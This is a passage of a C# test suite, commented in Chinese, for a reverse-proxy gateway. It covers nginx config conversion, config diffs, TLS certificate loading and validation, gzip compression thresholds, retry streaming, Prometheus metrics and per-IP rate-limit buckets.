        var transforms = literal.Value.GetProperty("Transforms").EnumerateArray().ToList();
        Check(transforms.Any(t => t.TryGetProperty("PathRemovePrefix", out var v) && v.GetString() == "/old"),
            "字面前缀 rewrite 应生成 PathRemovePrefix('/old')");
        Check(transforms.Any(t => t.TryGetProperty("PathPrefix", out var v) && v.GetString() == "/new"),
            "字面前缀 rewrite 应生成 PathPrefix('/new')");

        var capture = routes.EnumerateObject().First(r => r.Name.Contains("cap", StringComparison.Ordinal));
        Check(!capture.Value.TryGetProperty("Transforms", out _),
            "含捕获组的 rewrite 不得生成错误的转换，应交回人工");
        Check(result.Notes.Any(n => n.Contains("捕获组", StringComparison.Ordinal)),
            "含捕获组的 rewrite 应给出明确提示");
        return Task.CompletedTask;
    }

    private static Task TestConverterMultiServerNotes()
    {
        var result = NginxConfigConverter.Convert("""
            http {
                server { server_name a.example.com; location /a/ { proxy_pass http://127.0.0.1:5101; } }
                server { server_name b.example.com; location /b/ { proxy_pass http://127.0.0.1:5102; } }
            }
            """);
        Check(result.Notes.Any(n => n.Contains("server #1", StringComparison.Ordinal)),
            "多 server 块应输出第 1 个块的汇总");
        Check(result.Notes.Any(n => n.Contains("server #2", StringComparison.Ordinal)),
            "多 server 块应输出第 2 个块的汇总");
        Equal(2, result.RouteCount, "两个 server 块应各生成一条路由");
        return Task.CompletedTask;
    }

    // ------------------------------------------------------------------ 配置差异
    private static Task TestConfigDiffIdentical()
    {
        const string json = """
            {
              "ReverseProxy": {
                "Routes": { "api": { "ClusterId": "c1", "Match": { "Path": "/api/{**catch-all}" } } },
                "Clusters": { "c1": { "Destinations": { "d1": { "Address": "http://127.0.0.1:5101/" } } } }
              },
              "Gateway": { "RateLimit": { "PerMinute": 600 } }
            }
            """;
        var diff = GatewayConfigDiff.Compare(json, json);
        Check(diff.Error is null, "等价配置不应报错：" + diff.Error);
        Check(!diff.HasChanges, "等价配置不应产生差异行");
        Check(diff.Lines.Count == 0, "等价配置的差异行应为空");
        return Task.CompletedTask;
    }

    private static Task TestConfigDiffChanges()
    {
        const string current = """
            {
              "ReverseProxy": {
                "Routes": {
                  "api": { "ClusterId": "c1", "Match": { "Path": "/api/{**catch-all}" } },
                  "old": { "ClusterId": "c1", "Match": { "Path": "/old/{**catch-all}" } }
                },
                "Clusters": { "c1": { "Destinations": { "d1": { "Address": "http://127.0.0.1:5101/" } } } }
              },
              "Gateway": { "RateLimit": { "PerMinute": 600 } }
            }
            """;
        const string candidate = """
            {
              "ReverseProxy": {
                "Routes": {
                  "api": { "ClusterId": "c2", "Match": { "Path": "/api/{**catch-all}" } },
                  "web": { "ClusterId": "c2", "Match": { "Path": "/web/{**catch-all}" } }
                },
                "Clusters": { "c2": { "Destinations": { "d1": { "Address": "http://127.0.0.1:5200/" } } } }
              },
              "Gateway": { "RateLimit": { "PerMinute": 1200 } }
            }
            """;

        var diff = GatewayConfigDiff.Compare(current, candidate);
        Check(diff.Error is null, "合法 JSON 不应报错");
        Check(diff.HasChanges, "有差异时必须标记 HasChanges");

        Check(diff.Lines.Contains("+ ReverseProxy:Routes:web"), "应识别新增路由");
        Check(diff.Lines.Contains("- ReverseProxy:Routes:old"), "应识别删除路由");
        Check(diff.Lines.Contains("- ReverseProxy:Clusters:c1"), "应识别删除集群");
        Check(diff.Lines.Contains("+ ReverseProxy:Clusters:c2"), "应识别新增集群");
        Check(diff.Lines.Any(l => l.StartsWith("~ ReverseProxy:Routes:api:ClusterId", StringComparison.Ordinal)),
            "应识别路由 ClusterId 变更");
        Check(diff.Lines.Any(l => l.Contains("Gateway:RateLimit:PerMinute", StringComparison.Ordinal)),
            "应识别治理参数变更");
        return Task.CompletedTask;
    }

    private static Task TestConfigDiffInvalidJson()
    {
        var diff = GatewayConfigDiff.Compare("{ not json", "{}");
        Check(diff.Error is not null, "非法 JSON 必须返回错误而不是静默判定无差异");
        return Task.CompletedTask;
    }

    // ------------------------------------------------------------------ TLS / 生命周期

    private static Task TestCertificateFromPfx()
    {
        var dir = NewTempDir();
        try
        {
            using (var cert = NewSelfSigned("gw.test"))
                File.WriteAllBytes(Path.Combine(dir, "gw.pfx"), cert.Export(X509ContentType.Pfx, "p@ss-1234"));

            const String envName = "GW_TEST_PFX_PWD";
            Environment.SetEnvironmentVariable(envName, "p@ss-1234");
            try
            {
                var resolved = CertificateResolver.Resolve(new CertificateReference
                {
                    PfxPath = "gw.pfx",                 // 相对路径应按 baseDirectory 解析
                    PfxPassword = "${" + envName + "}"  // 口令来自环境变量，不落配置文件
                }, dir);

                Check(resolved.HasPrivateKey, "从 pfx 加载的证书必须带私钥");
                Check(resolved.Subject.Contains("CN=gw.test", StringComparison.OrdinalIgnoreCase),
                    "主题应包含 CN=gw.test，实际：" + resolved.Subject);
                Check(!CertificateResolver.IsExpired(resolved), "刚签发的证书不应被判为过期");
            }
            finally
            {
                Environment.SetEnvironmentVariable(envName, null);
            }
        }
        finally { TryDelete(dir); }
        return Task.CompletedTask;
    }

    private static Task TestCertificateStoreFallback()
    {
        var dir = NewTempDir();
        try
        {
            using (var cert = NewSelfSigned("gw-fallback.test"))
                File.WriteAllBytes(Path.Combine(dir, "gw.pfx"), cert.Export(X509ContentType.Pfx, "pwd"));

            var logs = new List<String>();
            var resolved = CertificateResolver.Resolve(new CertificateReference
            {
                // 存储里不可能存在的主题 + 可用的 pfx → 必须回退成功
                Subject = "CN=gw-fallback-missing-" + Guid.NewGuid().ToString("N"),
                StoreName = "My",
                StoreLocation = "LocalMachine",
                PfxPath = Path.Combine(dir, "gw.pfx"),
                PfxPassword = "pwd"
            }, dir, logs.Add);

            Check(resolved.HasPrivateKey, "存储未命中时必须回退到 pfx 并成功加载");
            Check(logs.Any(l => l.Contains("回退", StringComparison.Ordinal)),
                "回退到 pfx 是一种降级，必须留日志而不是静默切换");
        }
        finally { TryDelete(dir); }
        return Task.CompletedTask;
    }

    private static Task TestCertificateErrors()
    {
        // 1) 什么来源都没配：报错要说清"至少需要一种来源"
        var emptyMessage = AssertThrows(() => CertificateResolver.Resolve(new CertificateReference(), null));
        Check(emptyMessage.Contains("empty", StringComparison.OrdinalIgnoreCase),
            "空证书引用应给出 empty 提示，实际：" + emptyMessage);

        var dir = NewTempDir();
        try
        {
            using (var cert = NewSelfSigned("gw-env.test"))
                File.WriteAllBytes(Path.Combine(dir, "gw.pfx"), cert.Export(X509ContentType.Pfx, "secret"));

            // 2) ${ENV} 未设置：直接说"变量没设"，不要拿空口令去猜（两种错误现象完全一样）
            var envName = "GW_TEST_MISSING_" + Guid.NewGuid().ToString("N");
            var missingMessage = AssertThrows(() => CertificateResolver.Resolve(new CertificateReference
            {
                PfxPath = Path.Combine(dir, "gw.pfx"),
                PfxPassword = "${" + envName + "}"
            }, dir));
            Check(missingMessage.Contains(envName, StringComparison.Ordinal),
                "错误信息应包含缺失的环境变量名，实际：" + missingMessage);

            // 3) 口令错误：应提示 pfx 无法加载
            var wrongMessage = AssertThrows(() => CertificateResolver.Resolve(new CertificateReference
            {
                PfxPath = Path.Combine(dir, "gw.pfx"),
                PfxPassword = "wrong-password"
            }, dir));
            Check(wrongMessage.Contains("pfx", StringComparison.OrdinalIgnoreCase),
                "口令错误应提到 pfx，实际：" + wrongMessage);
        }
        finally { TryDelete(dir); }
        return Task.CompletedTask;
    }

    private static Task TestTlsValidation()
    {
        Check(TlsConfigValidator.Validate(new GatewayTlsOptions { Enabled = false }, null, false, out var ok0, out _),
            "未启用 TLS 时校验应通过：" + ok0);

        Check(!TlsConfigValidator.Validate(new GatewayTlsOptions { Enabled = true }, null, false, out var e1, out _),
            "Enabled=true 但无端点必须失败");
        Check(e1!.Contains("no Endpoints", StringComparison.OrdinalIgnoreCase), "错误应指出没有端点，实际：" + e1);

        var badPort = new GatewayTlsOptions { Enabled = true, Endpoints = new[] { new TlsEndpointOptions { Port = 70000 } } };
        Check(!TlsConfigValidator.Validate(badPort, null, false, out var e2, out _), "端口越界必须失败");
        Check(e2!.Contains("out of range", StringComparison.OrdinalIgnoreCase), "错误应指出端口范围，实际：" + e2);

        var badAddress = new GatewayTlsOptions { Enabled = true, Endpoints = new[] { new TlsEndpointOptions { Address = "gw.example.com" } } };
        Check(!TlsConfigValidator.Validate(badAddress, null, false, out var e3, out _), "监听地址不接受主机名");
        Check(e3!.Contains("invalid listen address", StringComparison.OrdinalIgnoreCase), "错误应指出地址非法，实际：" + e3);

        var duplicate = new GatewayTlsOptions
        {
            Enabled = true,
            Endpoints = new[] { new TlsEndpointOptions { Port = 443 }, new TlsEndpointOptions { Port = 443 } }
        };
        Check(!TlsConfigValidator.Validate(duplicate, null, false, out var e4, out _), "重复监听地址必须失败");
        Check(e4!.Contains("duplicate", StringComparison.OrdinalIgnoreCase), "错误应指出重复绑定，实际：" + e4);

        var sniWithoutDefault = new GatewayTlsOptions
        {
            Enabled = true,
            Endpoints = new[]
            {
                new TlsEndpointOptions
                {
                    Port = 443,
                    Sni = new Dictionary<String, CertificateReference>(StringComparer.OrdinalIgnoreCase)
                    {
                        ["a.example.com"] = new CertificateReference { Subject = "CN=a.example.com" }
                    }
                }
            }
        };
        Check(!TlsConfigValidator.Validate(sniWithoutDefault, null, false, out var e5, out _), "SNI 缺少默认证书必须失败");
        Check(e5!.Contains("default Certificate is empty", StringComparison.OrdinalIgnoreCase),
            "错误应指出缺默认证书，实际：" + e5);

        return Task.CompletedTask;
    }

    /// <summary>
    /// 明文端点的 HTTP/2 必须显式开启（h2c prior knowledge）：默认 Http1AndHttp2
    /// 没有 TLS/ALPN 可以协商，实际只有 HTTP/1.1，gRPC 会连不上。这里把映射与
    /// 配置闸门钉死：写错值要在启动前失败，不能变成"端口在听、gRPC 全断"。
    /// </summary>
    private static Task TestEndpointProtocols()
    {
        Check(TlsConfigValidator.TryMapProtocols(null, out var unset, out _)
              && unset == HttpProtocols.None, "留空必须沿用 Kestrel 默认（None）");
        Check(TlsConfigValidator.TryMapProtocols("  ", out var blank, out _)
              && blank == HttpProtocols.None, "空白同样视为不配置");
        Check(TlsConfigValidator.TryMapProtocols("Http1", out var h1, out _) && h1 == HttpProtocols.Http1,
            "Http1 映射");
        Check(TlsConfigValidator.TryMapProtocols("http2", out var h2, out _) && h2 == HttpProtocols.Http2,
            "大小写不敏感，http2 -> Http2（h2c）");
        Check(TlsConfigValidator.TryMapProtocols("HTTP1ANDHTTP2", out var both, out _)
              && both == HttpProtocols.Http1AndHttp2, "Http1AndHttp2 映射");
        Check(!TlsConfigValidator.TryMapProtocols("Http3", out _, out var h3Error)
              && h3Error!.Contains("not supported", StringComparison.OrdinalIgnoreCase),
            "Http3 必须明确拒绝而不是静默忽略");

        var h2c = new GatewayTlsOptions
        {
            Enabled = true,
            Endpoints = new[] { new TlsEndpointOptions { Port = 8080, Protocols = "Http2" } }
        };
        Check(TlsConfigValidator.Validate(h2c, null, false, out var ok1, out var notes1),
            "h2c 端点应通过校验：" + ok1);
        Check(!notes1.Any(n => n.Contains("HTTP/1.1 only", StringComparison.OrdinalIgnoreCase)),
            "显式 Http2 不该再提示只能 HTTP/1.1");

        var plain = new GatewayTlsOptions
        {
            Enabled = true,
            Endpoints = new[] { new TlsEndpointOptions { Port = 8081 } }
        };
        Check(TlsConfigValidator.Validate(plain, null, false, out _, out var notes2),
            "默认明文端点仍合法（老部署不受影响）");
        Check(notes2.Any(n => n.Contains("HTTP/1.1 only", StringComparison.OrdinalIgnoreCase)),
            "默认明文端点必须提示 h2 需要 TLS 或显式 Http2");

        var invalid = new GatewayTlsOptions
        {
            Enabled = true,
            Endpoints = new[] { new TlsEndpointOptions { Port = 8080, Protocols = "h2" } }
        };
        Check(!TlsConfigValidator.Validate(invalid, null, false, out var badError, out _)
              && badError!.Contains("Protocols", StringComparison.OrdinalIgnoreCase),
            "非法协议名必须在启动前拦下，实际：" + badError);

        return Task.CompletedTask;
    }

    private static Task TestTlsExpiredAndSyntaxOnly()
    {
        var dir = NewTempDir();
        try
        {
            using (var cert = NewSelfSigned("gw-expired.test",
                       DateTimeOffset.UtcNow.AddDays(-30), DateTimeOffset.UtcNow.AddDays(-1)))
            {
                File.WriteAllBytes(Path.Combine(dir, "expired.pfx"), cert.Export(X509ContentType.Pfx, "pwd"));
            }

            var expired = new GatewayTlsOptions
            {
                Enabled = true,
                Endpoints = new[]
                {
                    new TlsEndpointOptions
                    {
                        Name = "https",
                        Port = 443,
                        Certificate = new CertificateReference { PfxPath = "expired.pfx", PfxPassword = "pwd" }
                    }
                }
            };

            // 过期不阻断启动（与 nginx 一致），但必须给出告警
            Check(TlsConfigValidator.Validate(expired, dir, true, out var e1, out var warnings),
                "过期证书不应阻断启动：" + e1);
            Check(warnings.Any(w => w.Contains("expired", StringComparison.OrdinalIgnoreCase)),
                "过期证书必须产生告警，否则等于静默用一个浏览器会报警的证书");

            // 语法档（IIS 宿主）：证书根本不存在也不影响——TLS 由 IIS 终止
            var missingCert = new GatewayTlsOptions
            {
                Enabled = true,
                Endpoints = new[]
                {
                    new TlsEndpointOptions { Port = 8443, Certificate = new CertificateReference { PfxPath = "no-such-file.pfx" } }
                }
            };
            Check(TlsConfigValidator.Validate(missingCert, dir, resolveCertificates: false, out var e2, out _),
                "IIS 档只做语法校验，证书缺失不应失败：" + e2);
            Check(!TlsConfigValidator.Validate(missingCert, dir, resolveCertificates: true, out var e3, out _),
                "服务宿主档必须真实加载证书并失败");
            Check(e3!.Contains("Unable to load certificate", StringComparison.OrdinalIgnoreCase),
                "错误应指出证书加载失败，实际：" + e3);
        }
        finally { TryDelete(dir); }
        return Task.CompletedTask;
    }

    private static Task TestShutdownOptions()
    {
        Equal(TimeSpan.FromSeconds(30), new ShutdownOptions().DrainTimeout, "默认排空窗口应为 30 秒");
        Equal(TimeSpan.Zero, new ShutdownOptions { DrainSeconds = 0 }.DrainTimeout, "0 表示立即停止");
        Equal(TimeSpan.Zero, new ShutdownOptions { DrainSeconds = -5 }.DrainTimeout, "负数按 0 处理");
        Equal(TimeSpan.FromSeconds(ShutdownOptions.MaxDrainSeconds),
            new ShutdownOptions { DrainSeconds = 9999 }.DrainTimeout, "超过上限按上限处理");
        Equal(30, new ShutdownOptions().DrainSeconds, "默认值本身不应被改写");
        return Task.CompletedTask;
    }

    // ------------------------------------------------------------------ 压缩阈值

    private const string JsonContentType = "application/json; charset=utf-8";

    /// <summary>跑一遍压缩中间件，返回（上下文, 最终写出的字节）。</summary>
    private static async Task<(DefaultHttpContext Context, byte[] Body)> RunCompressionAsync(
        CompressionOptions options, Func<HttpContext, Task> writeBody, string acceptEncoding = "gzip")
    {
        var context = new DefaultHttpContext();
        var output = new MemoryStream();
        context.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(output));
        context.Request.Method = "GET";
        context.Request.Path = "/api/data";
        if (acceptEncoding.Length > 0) context.Request.Headers["Accept-Encoding"] = acceptEncoding;

        var middleware = new ThresholdResponseCompressionMiddleware(c => writeBody(c), options);
        await middleware.Invoke(context);
        return (context, output.ToArray());
    }

    private static byte[] Gunzip(byte[] data)
    {
        using var input = new MemoryStream(data);
        using var gzip = new GZipStream(input, CompressionMode.Decompress);
        using var output = new MemoryStream();
        gzip.CopyTo(output);
        return output.ToArray();
    }

    private static async Task TestCompressionSkipsSmallBody()
    {
        var payload = Encoding.UTF8.GetBytes("{\"ok\":true}");

        // 情形一：Content-Length 已知且小于阈值。
        var (known, knownBody) = await RunCompressionAsync(new CompressionOptions(), c =>
        {
            c.Response.ContentType = JsonContentType;
            c.Response.ContentLength = payload.Length;
            return c.Response.Body.WriteAsync(payload.AsMemory()).AsTask();
        });
        Check(!known.Response.Headers.ContainsKey("Content-Encoding"), "小响应不应被子压缩");
        Equal(payload.Length, knownBody.Length, "小响应应原样透传给客户端");

        // 情形二：长度未知（chunked）但实际很小——靠缓冲判定，同样不应压缩。
        var (chunked, chunkedBody) = await RunCompressionAsync(new CompressionOptions(), async c =>
        {
            c.Response.ContentType = JsonContentType;
            await c.Response.Body.WriteAsync(payload.AsMemory());
        });
        Check(!chunked.Response.Headers.ContainsKey("Content-Encoding"), "chunked 小响应也不应被压缩");
        Equal(payload.Length, chunkedBody.Length, "chunked 小响应应原样透传");
    }

    private static async Task TestCompressionCompressesLargeBody()
    {
        var payload = new byte[4096];
        for (var i = 0; i < payload.Length; i++) payload[i] = (byte)('a' + i % 26);

        // 情形一：Content-Length 已知且超过阈值——走零缓冲路径。
        var (known, knownBody) = await RunCompressionAsync(new CompressionOptions(), c =>
        {
            c.Response.ContentType = JsonContentType;
            c.Response.ContentLength = payload.Length;
            return c.Response.Body.WriteAsync(payload.AsMemory()).AsTask();
        });
        Equal("gzip", known.Response.Headers["Content-Encoding"].ToString(), "大响应应标记 gzip");
        Check(known.Response.ContentLength is null, "压缩后必须清除 Content-Length，否则客户端会按原长度卡住");
        Check(knownBody.Length < payload.Length, $"压缩后体积应更小（原始 {payload.Length}，实际 {knownBody.Length}）");
        Check(Gunzip(knownBody).SequenceEqual(payload), "解压结果必须与原响应体一致");
        Check(known.Response.Headers["Vary"].ToString().Contains("Accept-Encoding", StringComparison.Ordinal),
            "应声明 Vary: Accept-Encoding，避免缓存把压缩版发给不支持的客户端");

        // 情形二：长度未知，分多块写入——必须先缓冲到阈值，再一次性切到 gzip。
        var (chunked, chunkedBody) = await RunCompressionAsync(new CompressionOptions(), async c =>
        {
            c.Response.ContentType = JsonContentType;
            for (var offset = 0; offset < payload.Length; offset += 512)
            {
                await c.Response.Body.WriteAsync(payload.AsMemory(offset, Math.Min(512, payload.Length - offset)));
            }
        });
        Equal("gzip", chunked.Response.Headers["Content-Encoding"].ToString(), "chunked 大响应应标记 gzip");
        Check(Gunzip(chunkedBody).SequenceEqual(payload), "分块写入的响应解压后必须与原始字节完全一致");
    }

    private static async Task TestCompressionSkipsWithoutGzip()
    {
        var payload = new byte[4096];
        foreach (var acceptEncoding in new[] { "", "identity", "br", "gzip;q=0", "deflate, gzip;q=0" })
        {
            var (context, body) = await RunCompressionAsync(new CompressionOptions(), c =>
            {
                c.Response.ContentType = JsonContentType;
                c.Response.ContentLength = payload.Length;
                return c.Response.Body.WriteAsync(payload.AsMemory()).AsTask();
            }, acceptEncoding);

            Check(!context.Response.Headers.ContainsKey("Content-Encoding"),
                $"Accept-Encoding='{acceptEncoding}' 时不应压缩");
            Equal(payload.Length, body.Length, $"Accept-Encoding='{acceptEncoding}' 时应原样透传");
        }

        // 通配符与带权重的 gzip 都应视为可压缩。
        foreach (var acceptEncoding in new[] { "*", "gzip;q=0.8", "br;q=1, gzip;q=0.5" })
        {
            var (context, _) = await RunCompressionAsync(new CompressionOptions(), c =>
            {
                c.Response.ContentType = JsonContentType;
                c.Response.ContentLength = payload.Length;
                return c.Response.Body.WriteAsync(payload.AsMemory()).AsTask();
            }, acceptEncoding);
            Equal("gzip", context.Response.Headers["Content-Encoding"].ToString(),
                $"Accept-Encoding='{acceptEncoding}' 应压缩");
        }
    }

    private static async Task TestCompressionSkipsIneligible()
    {
        var payload = new byte[4096];

        // 上游已经压过了（br/gzip），再压一层只会让体积变大且客户端解不开。
        var (preEncoded, _) = await RunCompressionAsync(new CompressionOptions(), c =>
        {
            c.Response.ContentType = JsonContentType;
            c.Response.Headers["Content-Encoding"] = "br";
            return c.Response.Body.WriteAsync(payload.AsMemory()).AsTask();
        });
        Equal("br", preEncoded.Response.Headers["Content-Encoding"].ToString(), "不应覆盖已有的 Content-Encoding");

        // SSE 是增量推送的长连接，压缩会让首字节不可控，默认 MIME 列表刻意不含 text/event-stream。
        var (sse, _) = await RunCompressionAsync(new CompressionOptions(), c =>
        {
            c.Response.ContentType = "text/event-stream";
            return c.Response.Body.WriteAsync(payload.AsMemory()).AsTask();
        });
        Check(!sse.Response.Headers.ContainsKey("Content-Encoding"), "text/event-stream 不应被压缩");

        // 无正文状态码。
        var (noContent, _) = await RunCompressionAsync(new CompressionOptions(), c =>
        {
            c.Response.StatusCode = 204;
            c.Response.ContentType = JsonContentType;
            return Task.CompletedTask;
        });
        Check(!noContent.Response.Headers.ContainsKey("Content-Encoding"), "204 不应设置 Content-Encoding");

        // 分段响应（Content-Range）压缩会破坏 Range 语义。
        var (ranged, _) = await RunCompressionAsync(new CompressionOptions(), c =>
        {
            c.Response.ContentType = JsonContentType;
            c.Response.ContentLength = payload.Length;
            c.Response.Headers["Content-Range"] = "bytes 0-4095/9000";
            return c.Response.Body.WriteAsync(payload.AsMemory()).AsTask();
        });
        Check(!ranged.Response.Headers.ContainsKey("Content-Encoding"), "带 Content-Range 的响应不应被压缩");
    }

    private static async Task TestCompressionZeroThreshold()
    {
        // MinimumBodyBytes=0 等价于"不设阈值"，用于需要与老行为完全对齐的部署。
        var payload = Encoding.UTF8.GetBytes("tiny");
        var (context, body) = await RunCompressionAsync(new CompressionOptions { MinimumBodyBytes = 0 }, c =>
        {
            c.Response.ContentType = JsonContentType;
            c.Response.ContentLength = payload.Length;
            return c.Response.Body.WriteAsync(payload.AsMemory()).AsTask();
        });

        Equal("gzip", context.Response.Headers["Content-Encoding"].ToString(), "阈值 0 时小响应也应压缩");
        Check(Gunzip(body).SequenceEqual(payload), "解压结果必须与原响应体一致");
    }

    private static async Task TestCompressionFinishesWithAsyncWrites()
    {
        // 回归用例：GZipStream.Dispose() 会用同步 Write 写尾帧，Kestrel 的 HttpResponseStream
        // 在异步管道里会把这几个字节丢掉，线上表现是"curl 正常 200、gzip 却缺结束标记、解压直接 EOF"。
        // 这里用一条禁止同步写的流把契约钉死：压缩路径从缓冲到收尾必须全程异步写。
        var payload = new byte[8192];
        for (var i = 0; i < payload.Length; i++) payload[i] = (byte)('a' + i % 26);

        var context = new DefaultHttpContext();
        var sink = new AsyncOnlyStream();
        context.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(sink));
        context.Request.Method = "GET";
        context.Request.Headers["Accept-Encoding"] = "gzip";

        var middleware = new ThresholdResponseCompressionMiddleware(async c =>
        {
            c.Response.ContentType = JsonContentType;
            // 分块写入且每块都小于阈值，强制走"缓冲 → 达阈值 → 灌入 gzip"这条最容易出错的路径。
            for (var offset = 0; offset < payload.Length; offset += 256)
            {
                await c.Response.Body.WriteAsync(payload.AsMemory(offset, Math.Min(256, payload.Length - offset)));
            }
        }, new CompressionOptions());

        await middleware.Invoke(context);

        Equal("gzip", context.Response.Headers["Content-Encoding"].ToString(), "应压缩");
        Check(Gunzip(sink.ToArray()).SequenceEqual(payload), "gzip 必须完整（含结束标记），解压后与原始字节一致");
    }

    /// <summary>只允许异步写的流：任何同步写/同步刷都会抛错，用来暴露"同步写 Kestrel"的隐患。</summary>
    private sealed class AsyncOnlyStream : Stream
    {
        private readonly MemoryStream _inner = new();

        public Byte[] ToArray() => _inner.ToArray();

        public override Boolean CanRead => false;
        public override Boolean CanSeek => false;
        public override Boolean CanWrite => true;
        public override Int64 Length => _inner.Length;
        public override Int64 Position { get => _inner.Position; set => throw new NotSupportedException(); }

        public override void Flush() => throw new InvalidOperationException("不允许同步 Flush");
        public override Task FlushAsync(CancellationToken cancellationToken) => _inner.FlushAsync(cancellationToken);

        public override Int32 Read(Byte[] buffer, Int32 offset, Int32 count) => throw new NotSupportedException();
        public override Int64 Seek(Int64 offset, SeekOrigin origin) => throw new NotSupportedException();
        public override void SetLength(Int64 value) => throw new NotSupportedException();

        public override void Write(Byte[] buffer, Int32 offset, Int32 count)
            => throw new InvalidOperationException("不允许同步 Write");

        public override void Write(ReadOnlySpan<Byte> buffer)
            => throw new InvalidOperationException("不允许同步 Write");

        public override ValueTask WriteAsync(ReadOnlyMemory<Byte> buffer, CancellationToken cancellationToken = default)
            => _inner.WriteAsync(buffer, cancellationToken);

        public override Task WriteAsync(Byte[] buffer, Int32 offset, Int32 count, CancellationToken cancellationToken)
            => _inner.WriteAsync(buffer, offset, count, cancellationToken);
    }

    private static async Task TestRetryStreamsSuccessResponse()
    {
        // 回归用例：早期实现把整个响应体收进 MemoryStream 再一次性吐出去，
        // 结果 SSE / 大文件 / 分块推送全部变成"等后端写完才收到第一个字节"。
        // 现在 200 响应必须直通——每写一块就应立刻出现在目标流里。
        var sink = new MemoryStream();
        var context = new DefaultHttpContext();
        context.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(sink));
        context.Request.Method = "GET";
        context.Response.StatusCode = 200;

        var liveBytes = 0;
        var middleware = new RetryMiddleware(async c =>
        {
            c.Response.ContentType = "application/json";
            for (var i = 0; i < 3; i++)
            {
                await c.Response.Body.WriteAsync(new byte[8]);
                await c.Response.Body.FlushAsync();
                if (sink.Length > liveBytes) liveBytes = (int)sink.Length;
            }
        }, new RetryOptions { Enabled = true, MaxRetries = 1 });

        await middleware.Invoke(context);

        Check(liveBytes > 0, "200 响应必须边写边到达客户端，不能被整段缓冲（SSE/大文件流式能力）");
        Equal(24L, sink.Length, "三块 8 字节应全部写出");
    }

    private static async Task TestRetryReplaysRetryableStatus()
    {
        // 可重试状态码（默认 502/504）在响应未发送前仍要能换节点重放——这是重试唯一有价值的场景。
        var sink = new MemoryStream();
        var context = new DefaultHttpContext();
        context.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(sink));
        context.Request.Method = "GET";

        var attempts = 0;
        var middleware = new RetryMiddleware(async c =>
        {
            attempts++;
            if (attempts == 1)
            {
                c.Response.StatusCode = StatusCodes.Status502BadGateway;
                c.Response.ContentType = "text/plain";
                await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("bad gateway"));
                return;
            }

            c.Response.StatusCode = StatusCodes.Status200OK;
            c.Response.ContentType = "text/plain";
            await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("ok"));
        }, new RetryOptions { Enabled = true, MaxRetries = 1, RetryableStatusCodes = new[] { 502, 504 } });

        await middleware.Invoke(context);

        Equal(2, attempts, "502 应触发一次重试");
        Equal(200, context.Response.StatusCode, "重试后应是新节点的 200");
        Equal("ok", Encoding.UTF8.GetString(sink.ToArray()), "客户端只应看到重试后的响应体，不能混入首次失败的 502 正文");
    }

    /// <summary>
    /// 状态码计数已从 ConcurrentDictionary 换成定长数组（100–699，越界归 other）：
    /// 热路径从"取桶锁 + 委托调用"降为一次 Interlocked.Increment。本用例钉死映射关系与越界兜底，
    /// 避免优化把某个状态码算漏（指标一旦漏计，排障时会误判）。
    /// </summary>
    private static Task TestMetricsStatusCodeBuckets()
    {
        var (metrics, _, _) = NewMetrics();

        metrics.RecordEnd(200, "/a", 1);
        metrics.RecordEnd(200, "/a", 1);
        metrics.RecordEnd(404, "/a", 1);
        metrics.RecordEnd(100, "/a", 1);
        metrics.RecordEnd(699, "/a", 1);
        metrics.RecordEnd(0, "/a", 1);     // 越界（低于 100）→ other
        metrics.RecordEnd(700, "/a", 1);   // 越界（高于 699）→ other

        var snapshot = metrics.GetSnapshot();
        Equal(2L, snapshot.StatusCodes[200], "200 应计 2 次");
        Equal(1L, snapshot.StatusCodes[404], "404 应计 1 次");
        Equal(1L, snapshot.StatusCodes[100], "边界 100 必须落桶");
        Equal(1L, snapshot.StatusCodes[699], "边界 699 必须落桶");
        Equal(2L, snapshot.StatusCodes[0], "越界状态码统一归入 other");
        Check(!snapshot.StatusCodes.ContainsKey(700), "越界状态码不应单独成键");
        Equal(7L, snapshot.TotalRequests, "总量与分桶无关，应完整计 7");

        var text = metrics.RenderPrometheus();
        Check(text.Contains("gateway_requests_by_status{code=\"200\"} 2", StringComparison.Ordinal),
            "Prometheus 应输出 200 的计数");
        Check(text.Contains("gateway_requests_by_status{code=\"other\"} 2", StringComparison.Ordinal),
            "Prometheus 应把越界状态码输出为 other 标签");
        return Task.CompletedTask;
    }

    /// <summary>
    /// 路径标签是scan/随机 token 最容易撑爆的高基数维度。上限必须生效：
    /// 新前缀归入 other（总量不丢），且 /metrics 不会被几十 MB 的路径明细拖死。
    /// </summary>
    private static Task TestMetricsPathLabelCap()
    {
        var (metrics, _, _) = NewMetrics(metricsOptions: new MetricsOptions
        {
            IncludePathLabels = true,
            MaxPathLabels = 3
        });

        for (var i = 0; i < 100; i++)
        {
            metrics.RecordEnd(200, $"/r{i}/api/echo", 1);
        }

        Equal(4, metrics.PathLabelCount, "3 个真实前缀 + 1 个 other 桶，不应随请求数增长");
        Equal(97L, metrics.PathLabelOverflow, "超出上限的 97 个前缀应计入溢出计数");
        Equal(100L, metrics.GetSnapshot().TotalRequests, "归入 other 不是丢弃，总量仍须完整");

        var text = metrics.RenderPrometheus();
        Check(text.Contains("gateway_requests_by_path{path=\"other\"} 97", StringComparison.Ordinal),
            "Prometheus 应输出 other 桶的累计计数");
        Check(text.Contains("gateway_metrics_path_labels_overflow_total 97", StringComparison.Ordinal),
            "Prometheus 应输出溢出计数器");

        // 已知前缀仍按原路径细分，不能被 other 吞掉；再打一次后重新渲染应为 2
        metrics.RecordEnd(200, "/r0/api/echo", 1);
        Check(metrics.RenderPrometheus().Contains("gateway_requests_by_path{path=\"/r0\"} 2", StringComparison.Ordinal),
            "表内前缀应继续按原路径计数，不算溢出");
        return Task.CompletedTask;
    }

    /// <summary>
    /// 限流分桶键改成 IPAddress：热路径不再 RemoteIpAddress.ToString()（每请求一个字符串 + 字符串哈希）。
    /// 风险是"不同实例不相等"导致每个请求新建一个桶、限流失效，本用例用全新实例打同一 IP 钉死这点。
    /// </summary>
    private static Task TestRateLimitIpAddressBuckets()
    {
        var state = new RateLimitState(new RateLimitOptions
        {
            PerMinute = 1,
            Burst = 0,
            DelayEnabled = false,
            PerIp = true,
            MaxIpBuckets = 10,
            BucketIdleMinutes = 30
        });

        // 每次都是新的 IPAddress 实例（Kestrel 每请求也这样），必须命中同一个桶
        var first = state.Acquire(System.Net.IPAddress.Parse("10.1.2.3"));
